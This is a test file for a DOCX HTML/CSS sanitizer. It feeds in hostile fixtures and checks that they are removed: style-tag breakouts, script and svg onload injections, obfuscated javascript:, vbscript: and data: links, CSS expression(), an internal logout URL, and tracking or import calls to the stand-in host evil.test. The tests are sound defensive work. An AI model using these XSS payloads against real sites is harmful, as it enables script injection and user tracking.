import { describe, it, expect } from 'vitest';
import {
    sanitizeDocxCss,
    sanitizeDocxHtml,
    sanitizeDocxStyleContainer,
} from '../documentSanitizer';

describe('documentSanitizer (SEC-44)', () => {
    it('strips </style> breakout payloads, @import, and external url(...) from DOCX CSS', () => {
        const maliciousCss = `
            @import url("https://evil.test/leak.css");
            .docx > p { color: #111; }
            </style><meta http-equiv="refresh" content="0;url=https://evil.test"><script>alert(1)</script><style>
            .bg { background-image: url(https://evil.test/pixel.png); }
            .api { background: url('/api/auth/logout'); }
            .svg { background: url('data:image/svg+xml;base64,PHN2Zz4='); }
            .ok { background: url('data:image/png;base64,iVBORw0KGgo='); }
            .ie { width: expression(alert(1)); }
        `;
        const cleaned = sanitizeDocxCss(maliciousCss);

        expect(cleaned.toLowerCase()).not.toContain('</style');
        expect(cleaned).not.toContain('<');
        expect(cleaned.toLowerCase()).not.toContain('@import');
        expect(cleaned).not.toContain('evil.test');
        expect(cleaned).not.toContain('/api/auth/logout');
        expect(cleaned).not.toContain('image/svg+xml');
        expect(cleaned.toLowerCase()).not.toContain('expression(');
        // Preserves safe CSS child combinator and safe base64 PNG data URL
        expect(cleaned).toContain('.docx > p { color: #111; }');
        expect(cleaned).toContain("url('data:image/png;base64,iVBORw0KGgo=')");
    });

    it('extracts only sanitized <style> blocks from styleContainer and ignores injected HTML tags', () => {
        const container = document.createElement('div');
        container.innerHTML =
            '<style>.p { font-size: 12px; }</style><script>alert(1)</script><meta http-equiv="refresh" content="0;url=https://evil.test">';

        const styleBlock = sanitizeDocxStyleContainer(container);
        expect(styleBlock).toBe('<style>.p { font-size: 12px; }</style>');
        expect(styleBlock).not.toContain('<script');
        expect(styleBlock).not.toContain('<meta');
    });

    it('sanitizes DOCX HTML with DOMPurify, blocking active elements, event handlers, and unsafe URLs', () => {
        const dirtyHtml = `
            <div class="docx-wrapper">
                <p onclick="alert(1)" style="color: red; background: url(https://evil.test/t.png)">Hello</p>
                <script>alert('xss')</script>
                <iframe src="https://evil.test"></iframe>
                <svg onload="alert(1)"><foreignObject><script>alert(1)</script></foreignObject></svg>
                <form action="https://evil.test"><input name="x" /><button formaction="javascript:alert(1)">Go</button></form>
                <a id="good" href="https://example.com">Safe Link</a>
                <a id="bad-js" href="  java\tscript:alert(1)">JS Link</a>
                <a id="bad-vb" href="vbscript:msgbox(1)">VB Link</a>
                <a id="bad-data" href="data:text/html,<script>alert(1)</script>">Data Link</a>
                <img id="good-img" src="data:image/png;base64,iVBORw0KGgo=" alt="ok" />
                <img id="bad-svg" src="data:image/svg+xml;base64,PHN2Zz4=" alt="svg" />
                <img id="bad-ext" src="https://evil.test/tracker.png" alt="tracker" />
            </div>
        `;

        const cleanHtml = sanitizeDocxHtml(dirtyHtml);
        const doc = new DOMParser().parseFromString(cleanHtml, 'text/html');

        expect(doc.querySelector('script')).toBeNull();
        expect(doc.querySelector('iframe')).toBeNull();
        expect(doc.querySelector('svg')).toBeNull();
        expect(doc.querySelector('form')).toBeNull();
        expect(doc.querySelector('input')).toBeNull();

        const p = doc.querySelector('p');
        expect(p?.textContent).toBe('Hello');
        expect(p?.getAttribute('onclick')).toBeNull();
        expect(p?.getAttribute('style')).not.toContain('evil.test');

        const goodLink = doc.getElementById('good');
        expect(goodLink?.getAttribute('href')).toBe('https://example.com/');
        expect(goodLink?.getAttribute('target')).toBe('_blank');
        expect(goodLink?.getAttribute('rel')).toBe('noopener noreferrer');

        expect(doc.getElementById('bad-js')?.getAttribute('href')).toBeNull();
        expect(doc.getElementById('bad-vb')?.getAttribute('href')).toBeNull();
        expect(doc.getElementById('bad-data')?.getAttribute('href')).toBeNull();

        expect(doc.getElementById('good-img')?.getAttribute('src')).toBe(
            'data:image/png;base64,iVBORw0KGgo='
        );
        expect(doc.getElementById('bad-svg')?.getAttribute('src')).toBeNull();
        expect(doc.getElementById('bad-ext')?.getAttribute('src')).toBeNull();
    });
});
